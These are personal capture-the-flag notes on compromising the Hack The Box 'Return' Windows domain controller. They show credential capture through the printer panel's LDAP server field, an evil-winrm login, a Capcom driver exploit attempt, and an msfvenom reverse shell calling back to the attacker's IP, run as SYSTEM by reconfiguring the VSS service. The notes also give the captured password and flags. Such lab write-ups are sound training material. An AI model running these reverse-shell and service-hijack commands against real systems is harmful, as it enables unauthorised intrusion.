# Enumeration

| Property            | Value                                                                           |
| ------------------- | ------------------------------------------------------------------------------- |
| IP                  | 10.10.11.108                                                                    |
| OS                  | Windows 10, Windows Server 2019, Windows Server 2016, release 1809, build 17763 |
| Ports               | 53, 80, 88, 135, 139, 389, 445, 636, 5985 and more DC ports                     |
| Domain              | return.local                                                                    |
| Hostname            | PRINTER                                                                         |
| Web server          | Microsoft IIS httpd 10.0                                                        |
| Web server language | PHP 7.4.13                                                                      |

HTTP (port 80)
- Server: Microsoft IIS httpd 10.0
- Service: HTB Printer Admin Panel
- PHP extension
- Found username `svc_printer`
- Use `feroxbuster` to find interesting pages -> only settings.php seems useful so far
- "Server address" = printer.return.local
- Server port = 389
- Can update the page with our own password. Try to update it to 'duncanisgoed' -> SMB login still fails though -> turns out the new password isn't sent with the request anyway
- Change IP to my own (10.10.14.18) -> obtain gibberish data: `1edFg43012!!` -> could be a password though -> try `netexec smb $ip -u 'svc-printer' -p '1edFg43012!!'` -> works!

SMB (port 445)
- `enum4linux-ng` found OS info
- Guest account disabled. Null session access denied.
- Try credentials with `netexec smb $ip -u 'svc-printer' -p $pass`

LDAP (port 636)

User shell
- `evil-winrm -i $ip -u $user -p $pass` -> get user.txt from the user's desktop
- Username: `return\svc-printer`
- Hostname: `printer`
- Interesting privileges from `whoami /priv`: maybe `SeLoadDriverPrivilege` and `SeBackupPrivilege`
- Groups: Print Operators, Server Operators
	- Group "Server Operators" can start and stop new services, so that could work

Privilege escalation
- Potential paths: `SeLoadDriverPrivilege` or configuring a malicious service that runs as admin
	- User doesn't have the access required to list running services though
- Google "SeLoadDriverPrivilege exploit" and find [this GitHub repo with an exploit](https://github.com/k4sth4/SeLoadDriverPrivilege) using the infamous ExploitCapcom.exe
	- Upload eoploaddriver_x64.exe, Capcom.sys, and ExploitCapcom.exe to the target
	- If the privilege is disabled, enable it with `.\eoploaddriver_x64.exe System\\CurrentControlSet\\dfserv C:\\Temp\\Capcom.sys`
	- Load Capcom driver: `.\ExploitCapcom.exe LOAD C:\\Temp\\Capcom.sys`
	- Run a command: `.\ExploitCapcom.exe EXPLOIT whoami`
	- Upload a reverse shell or `nc64.exe` and run it to get SYSTEM
- Malicious service path
	- In `evil-winrm`: `upload revy.exe`
	- On target -> actually had to run everything over `cmd.exe` for some reason
		- `sc config VSS binpath="C:\ProgramData\revy.exe"`
			- Becomes `cmd.exe /c 'sc.exe config VSS binpath="C:\ProgramData\revy.exe"'` from PS
		- `sc stop VSS` -> becomes `cmd.exe /c 'sc.exe stop VSS'`
		- `sc start VSS` -> becomes `cmd.exe /c 'sc.exe start VSS'`

Commands
```bash
# Initial enum
nmap -T4 -sS  -p- 10.10.11.108
nmap -T4 -sS  -p- 10.10.11.108 -A

# SMB
enum4linux -A $ip
smbclient -U '%' -N -L $ip  # And variants for guest user

# HTTP
feroxbuster --url http://$ip/ --wordlist /usr/share/wordlists/dirb/common.txt --extensions php,txt

# Login
netexec smb $ip -u 'svc-printer' -p '1edFg43012!!'  # Success
evil-winrm -i $ip -u $user -p $pass  # Shell

# Windows/AD
whoami /priv
net user $username
impacket-GetUserSPNs return.local/$user:$pass -dc-ip $ip  # No results

# Privilege escalation that didn't work
## File uploads
git clone https://github.com/k4sth4/SeLoadDriverPrivilege.git
nxc smb $ip -u $user -p $pass --put-file eoploaddriver_x64.exe '\Users\svc-printer\Documents\eoploaddriver_x64.exe'
nxc smb $ip -u $user -p $pass --put-file ExploitCapcom.exe '\Users\svc-printer\Documents\ExploitCapcom.exe'
nxc smb $ip -u $user -p $pass --put-file Capcom.sys  '\Users\svc-printer\Documents\Capcom.sys'
nxc smb $ip -u $user -p $pass --put-file revy.exe '\Users\svc-printer\Documents\revy.exe'
## Running the exploit on the remote host
.\ExploitCapcom.exe LOAD C:/Users/svc-printer/Documents/Capcom.sys
.\ExploitCapcom.exe EXPLOIT ./revy.exe

# Privilege escalation through service stop/start that did work
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.18 LPORT=443 -f exe -o revy.exe
nc -lvnp 443
## On target
cmd.exe /c 'sc.exe config VSS binpath="C:\ProgramData\revy.exe"'
cmd.exe /c 'sc.exe stop VSS'
cmd.exe /c 'sc.exe start VSS'
```
# Exploitation
```bash
evil-winrm -i '10.10.11.108' -u 'svc-printer' -p '1edFg43012!!'

msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.18 LPORT=443 -f exe -o revy.exe  # Local
nc -lvnp 443  # Local
upload revy.exe  # Command in evil-winrm
# On target
cmd.exe /c 'sc.exe config VSS binpath="C:\ProgramData\revy.exe"'
cmd.exe /c 'sc.exe stop VSS'
cmd.exe /c 'sc.exe start VSS'
```

# Data

# Flags
user.txt: 558bf7ac663faaf8033d6f4d658d5cf1
root.txt: 4881db5b0ad4c2e6d842fb914f99921d
# Lessons
Misc
- When you can manipulate a request's IP, change it to your own and monitor incoming data with `netcat`, Wireshark, or `tcpdump`
- File upload when you have user credentials and there's an open SMB port: `netexec smb $ip -u $user - p $pass --put-file test.txt \\Users\\target_user\\test.txt`
	- Also works with `'\Users\target_user\test.txt'`, i.e., single backslashes and quotes -> can't figure out how to add the share though, e,.g., `\\C$\`
	- File copy over WinRM: `winrmcp` by `impacket`
	- `smbclient` also a decent option
	- `impacket-smbclient` also good
- `evil-winrm` allows you to just type `upload local_file.txt` for direct uploads to the directory you're in
- Get processor architecture on Windows in PS with `$env:PROCESSOR_ARCHITECTURE`
